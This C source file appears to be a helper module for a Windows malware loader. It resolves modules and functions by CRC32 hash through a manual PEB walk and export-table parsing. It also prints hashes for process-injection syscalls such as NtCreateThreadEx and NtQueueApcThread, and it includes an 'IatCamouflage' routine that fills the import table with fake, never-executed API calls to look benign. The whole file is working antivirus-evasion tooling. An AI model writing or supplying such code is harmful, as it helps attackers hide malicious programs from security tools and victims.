#include "Include/Helper.h"


// The `extern` keyword sets the `memset` function as an external function.
extern void* __cdecl memset(void*, int, size_t);
// The `#pragma intrinsic(memset)` and #pragma function(memset) macros are Microsoft-specific compiler instructions.
// They force the compiler to generate code for the memset function using a built-in intrinsic function.
#pragma intrinsic(memset)
#pragma function(memset)

void* __cdecl memset(void* Destination, int Value, size_t Size) {
	// logic similar to memset's one
	unsigned char* p = (unsigned char*)Destination;
	while (Size > 0) {
		*p = (unsigned char)Value;
		p++;
		Size--;
	}
	return Destination;
}

// Declare external function
extern void* __cdecl memcpy(void*, const void*, size_t);
// Use intrinsic pragma
#pragma intrinsic(memcpy)
#pragma function(memcpy)

void* __cdecl memcpy(void* Destination, const void* Source, size_t Size) {
	unsigned char* dest = (unsigned char*)Destination;
	const unsigned char* src = (const unsigned char*)Source;

	while (Size > 0) {
		*dest = *src;
		dest++;
		src++;
		Size--;
	}

	return Destination;
}

// For C code - remove the extern "C" wrapper
int _fltused = 1;

// replacement for RtlSecureZeroMemory
void _ZeroMemory(void* dest, size_t count) {

	char* dest2 = (char*)dest;

	while (count--)
		*dest2++ = 0x00;
}

void* MemCopy(void* dest, const void* src, size_t count) {

	char* dest2			= (char*)dest;
	const char* src2	= (const char*)src;

	while (count--)
		*dest2++ = *src2++;

	return dest;
}

UINT32 CRC32B_2(LPCSTR cString) {

	UINT32      uMask = 0x00,
		uHash = 0xFFFFFFFF;
	INT         i = 0x00;

	while (cString[i] != 0) {

		uHash = uHash ^ (UINT32)cString[i];

		for (int ii = 0; ii < 8; ii++) {

			uMask = -1 * (uHash & 1);
			uHash = (uHash >> 1) ^ (0xEDB88320 & uMask);
		}

		i++;
	}

	return ~uHash ^ H_KEY;
}

SIZE_T StringLengthA(IN LPCSTR String) {

	LPCSTR String2;

	for (String2 = String; *String2; ++String2);

	return (String2 - String);
}

HMODULE GetModH(IN UINT32 uModuleHash) {


	PPEB                    pPeb = NULL;
	PPEB_LDR_DATA           pLdr = NULL;
	PLDR_DATA_TABLE_ENTRY   pDte = NULL;

	pPeb = (PPEB)__readgsqword(0x60);
	pLdr = (PPEB_LDR_DATA)(pPeb->LoaderData);
	pDte = (PLDR_DATA_TABLE_ENTRY)(pLdr->InMemoryOrderModuleList.Flink);

	PLIST_ENTRY pListHead = &pLdr->InMemoryOrderModuleList;
	PLIST_ENTRY pCurrentElement = pListHead->Flink;

	//Return the handle of the local .exe image
	if (!uModuleHash)
		return (HMODULE)pDte->InInitializationOrderLinks.Flink;

	while (pCurrentElement != pListHead) {

		if (pDte->FullDllName.Buffer && pDte->FullDllName.Length < MAX_PATH) {

			CHAR    cLDllName[MAX_PATH] = { 0 };
			DWORD   x = 0x00;

			//w// printf(L"\t[+]DLL Name: %s\n", pDte->FullDllName.Buffer);

			while (pDte->FullDllName.Buffer[x]) {

				CHAR	wC = pDte->FullDllName.Buffer[x];

				// Convert to lowercase
				if (wC >= 'A' && wC <= 'Z')
					cLDllName[x] = wC - 'A' + 'a';
				// Copy other characters (numbers, special characters ...)
				else
					cLDllName[x] = wC;

				x++;
			}

			cLDllName[x] = '\0';


			// printf("[+] %s\n", cLDllName);

			UINT32 uModuleHashTest = CRC32B_2(cLDllName);
			UINT32 uModuleHashTest2 = CRC32B_2((LPCSTR)pDte->FullDllName.Buffer);
			//printf("HASH of %s: 0x%0.2X\n",cLDllName,((LPCSTR)pDte->FullDllName.Buffer));
			if (CRC32B_2((LPCSTR)pDte->FullDllName.Buffer) == uModuleHash || CRC32B_2(cLDllName) == uModuleHash)
				return (HMODULE)pDte->InInitializationOrderLinks.Flink;
		}

		// Move to the next node in the linked list
		pCurrentElement = pCurrentElement->Flink;
		pDte = (PLDR_DATA_TABLE_ENTRY)pCurrentElement;
	}

	return NULL;
}

FARPROC CustomGetProcA(IN HMODULE hModule, IN UINT32 uApiHash) {

	PBYTE                           pBase = (PBYTE)hModule;
	PIMAGE_NT_HEADERS               pImgNtHdrs = NULL;
	PIMAGE_EXPORT_DIRECTORY         pImgExportDir = NULL;
	PDWORD                          pdwFunctionNameArray = NULL;
	PDWORD                          pdwFunctionAddressArray = NULL;
	PWORD                           pwFunctionOrdinalArray = NULL;
	DWORD                           dwImgExportDirSize = 0x00;

	if (!hModule || !uApiHash)
		return NULL;

	pImgNtHdrs = (PIMAGE_NT_HEADERS)(pBase + ((PIMAGE_DOS_HEADER)pBase)->e_lfanew);
	if (pImgNtHdrs->Signature != IMAGE_NT_SIGNATURE)
		return NULL;

	pImgExportDir = (PIMAGE_EXPORT_DIRECTORY)(pBase + pImgNtHdrs->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
	dwImgExportDirSize = pImgNtHdrs->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
	pdwFunctionNameArray = (PDWORD)(pBase + pImgExportDir->AddressOfNames);
	pdwFunctionAddressArray = (PDWORD)(pBase + pImgExportDir->AddressOfFunctions);
	pwFunctionOrdinalArray = (PWORD)(pBase + pImgExportDir->AddressOfNameOrdinals);

	for (DWORD i = 0; i < pImgExportDir->NumberOfFunctions; i++) {

		CHAR* pFunctionName = (CHAR*)(pBase + pdwFunctionNameArray[i]);
		PVOID	pFunctionAddress = (PVOID)(pBase + pdwFunctionAddressArray[pwFunctionOrdinalArray[i]]);

		// printf("%s: 0x%p\n", pFunctionName, pFunctionAddress);
		// printf("0x%0.2X\n", CRC32B_2(pFunctionName));


		if (CRC32B_2(pFunctionName) == uApiHash) {

			// Forwarded functions support:
			if ((((ULONG_PTR)pFunctionAddress) >= ((ULONG_PTR)pImgExportDir)) &&
				(((ULONG_PTR)pFunctionAddress) < ((ULONG_PTR)pImgExportDir) + dwImgExportDirSize)
				) {

				CHAR	cForwarderName[MAX_PATH] = { 0 };
				DWORD	dwDotOffset = 0x00;
				PCHAR	pcFunctionMod = NULL;
				PCHAR	pcFunctionName = NULL;

				MemCopy(cForwarderName, pFunctionAddress, StringLengthA((PCHAR)pFunctionAddress));

				//// printf("Forwarder Name: %s\n", cForwarderName);

				for (int i = 0; i < StringLengthA((PCHAR)cForwarderName); i++) {

					if (((PCHAR)cForwarderName)[i] == '.') {
						dwDotOffset = i;
						cForwarderName[i] = 0;
						break;
					}
				}

				pcFunctionMod = cForwarderName;
				pcFunctionName = cForwarderName + dwDotOffset + 1;
				fnLoadLibraryA pLoadLibraryA = NULL;

				if (g_Modules.init && g_API.loadlibraryInit) {
					pLoadLibraryA = (fnLoadLibraryA)CustomGetProcA(g_Modules.h_kernel32, (UINT32)g_API.pLoadLibraryA);
				}
				else {

					pLoadLibraryA = (fnLoadLibraryA)CustomGetProcA(GetModH(kernel32_HSH), LoadLibraryA_HSH);
				}
				if (pLoadLibraryA != NULL)
					return CustomGetProcA(pLoadLibraryA(pcFunctionMod), CRC32B_2(pcFunctionName));
			}
			return (FARPROC)pFunctionAddress;
		}

	}

	return NULL;
}


VOID RtlInitUnicodeString(OUT PUNICODE_STRING DestinationString, IN PCWSTR SourceString) {

	if (SourceString) {

		LPCWSTR		String2;

		for (String2 = SourceString; *String2; ++String2);

		SIZE_T	DestSize = ((int)(String2 - SourceString)) * sizeof(WCHAR);
		DestinationString->Length = (USHORT)DestSize;
		DestinationString->MaximumLength = (USHORT)DestSize + sizeof(WCHAR);
	}
	else {
		DestinationString->Length = 0x00;
		DestinationString->MaximumLength = 0x00;
	}

	DestinationString->Buffer = (PWCHAR)SourceString;
}


LPVOID LdrLoadDll(IN LPWSTR ModuleName) {

	NTSTATUS            STATUS = 0x00;
	UNICODE_STRING      usDllName = { 0 };
	LPVOID              pModule = NULL;
	fnLdrLoadDll        pLdrLoadDll = NULL;

	if ((pLdrLoadDll = g_API.pLdrLoadDll) == NULL) {
		// printf("[!] GetProcAddress Failed With Error: %d \n", GetLastError());
		return NULL;
	}

	RtlInitUnicodeString(&usDllName, ModuleName);

	if ((STATUS = pLdrLoadDll(NULL, NULL, &usDllName, &pModule)) != 0x00) {
		// printf("[!] LdrLoadDll Failed With Error: 0x%0.8X \n", STATUS);
		return NULL;
	}

	return pModule;
}

#ifdef _DEBUG
void PrintHashes() {
	printf("Hashing funcs:\n");
	printf("#define NtAllocateVirtualMemory_CRC32 \t 0x%0.2X\n", CRC32BA("NtAllocateVirtualMemory"));
	printf("#define NtProtectVirtualMemory_CRC32 \t 0x%0.2X\n", CRC32BA("NtProtectVirtualMemory"));
	printf("#define NtCreateThreadEx_CRC32 \t 0x%0.2X\n", CRC32BA("NtCreateThreadEx"));
	printf("#define NtWaitForSingleObject_CRC32 \t 0x%0.2X\n", CRC32BA("NtWaitForSingleObject"));
	printf("#define NtQueueApcThread_CRC32 \t 0x%0.2X\n", CRC32BA("NtQueueApcThread"));
	printf("#define NtOpenSection_CRC32 \t 0x%0.2X\n", CRC32BA("NtOpenSection"));
	printf("#define NtMapViewOfSection_CRC32 \t 0x%0.2X\n", CRC32BA("NtMapViewOfSection"));
	printf("#define NtUnmapViewOfSection_CRC32 \t 0x%0.2X\n", CRC32BA("NtUnmapViewOfSection"));
	printf("#define NtClose_CRC32 \t 0x%0.2X\n", CRC32BA("NtClose"));

	// CRC32BA_2 hashes
	printf("#define wsprintfW_CRC32 \t 0x%0.2X\n", CRC32B_2("wsprintfW"));
	printf("#define HeapFree_CRC32 \t 0x%0.2X\n", CRC32B_2("HeapFree"));
	printf("#define GetTickCount64_CRC32 \t 0x%0.2X\n", CRC32B_2("GetTickCount64"));
	printf("#define HeapAlloc_CRC32 \t 0x%0.2X\n", CRC32B_2("HeapAlloc"));
	printf("#define GetProcessHeap_CRC32 \t 0x%0.2X\n", CRC32B_2("GetProcessHeap"));
	printf("#define LocalAlloc_CRC32 \t 0x%0.2X\n", CRC32B_2("LocalAlloc"));
	printf("#define RtlAllocateHeap_CRC32 \t 0x%0.2X\n", CRC32B_2("RtlAllocateHeap"));




	// CAREFUL WITH CRC32BA and CRC32BA_2
	printf("Press <Enter> to Continue...\n");
	getchar();
}
#endif


// Generate a random compile-time seed
int RandomCompileTimeSeed(void)
{
	return '0' * -40271 +
		__TIME__[7] * 1 +
		__TIME__[6] * 10 +
		__TIME__[4] * 60 +
		__TIME__[3] * 600 +
		__TIME__[1] * 3600 +
		__TIME__[0] * 36000;
}


// A dummy function that makes the if-statement in 'IatCamouflage' interesting for the compiler
PVOID Helper(PVOID* ppAddress) {

	fnGetProcessHeap pGetProcessHeap = (fnGetProcessHeap)g_API.pGetProcessHeap;
	fnRtlAllocateHeap pRtlAllocateHeap= (fnRtlAllocateHeap)g_API.pRtlAllocateHeap;
	
	PVOID pAddress = pRtlAllocateHeap(pGetProcessHeap(), HEAP_ZERO_MEMORY, 0xFF);
	if (!pAddress)
		return NULL;

	// setting the first 4 bytes in pAddress to be equal to a random number (less than 255)
	*(int*)pAddress = RandomCompileTimeSeed() % 0xFF;

	// saving the base address by pointer
	*ppAddress = pAddress;

	// returning it
	return pAddress;
}


// Function that imports WinAPIs but never uses them
VOID IatCamouflage() {

	PVOID		pAddress	= NULL;
	int*		A			= (int*)Helper(&pAddress);

	// Impossible if-statement that will never run
	if (*A > 350) {

		// some random whitelisted WinAPIs
		unsigned __int64 i = MessageBoxA(NULL, NULL, NULL, NULL);
		i = GetLastError();
		i = SetCriticalSectionSpinCount((LPCRITICAL_SECTION)NULL, 0);
		i = GetWindowContextHelpId((HWND)NULL);
		i = GetWindowLongPtrW((HWND)NULL, 0);
		i = RegisterClassW((WNDCLASSW*)NULL);
		i = IsWindowVisible((HWND)NULL);
		i = ConvertDefaultLocale((LCID)NULL);
		i = MultiByteToWideChar(0, 0, (LPCCH)NULL, 0, NULL, (LPCWSTR)NULL);
		i = IsDialogMessageW(0, NULL);
	}

	// Freeing the buffer allocated in 'Helper'
	HeapFree(g_API.pGetProcessHeap(), 0, pAddress);
}
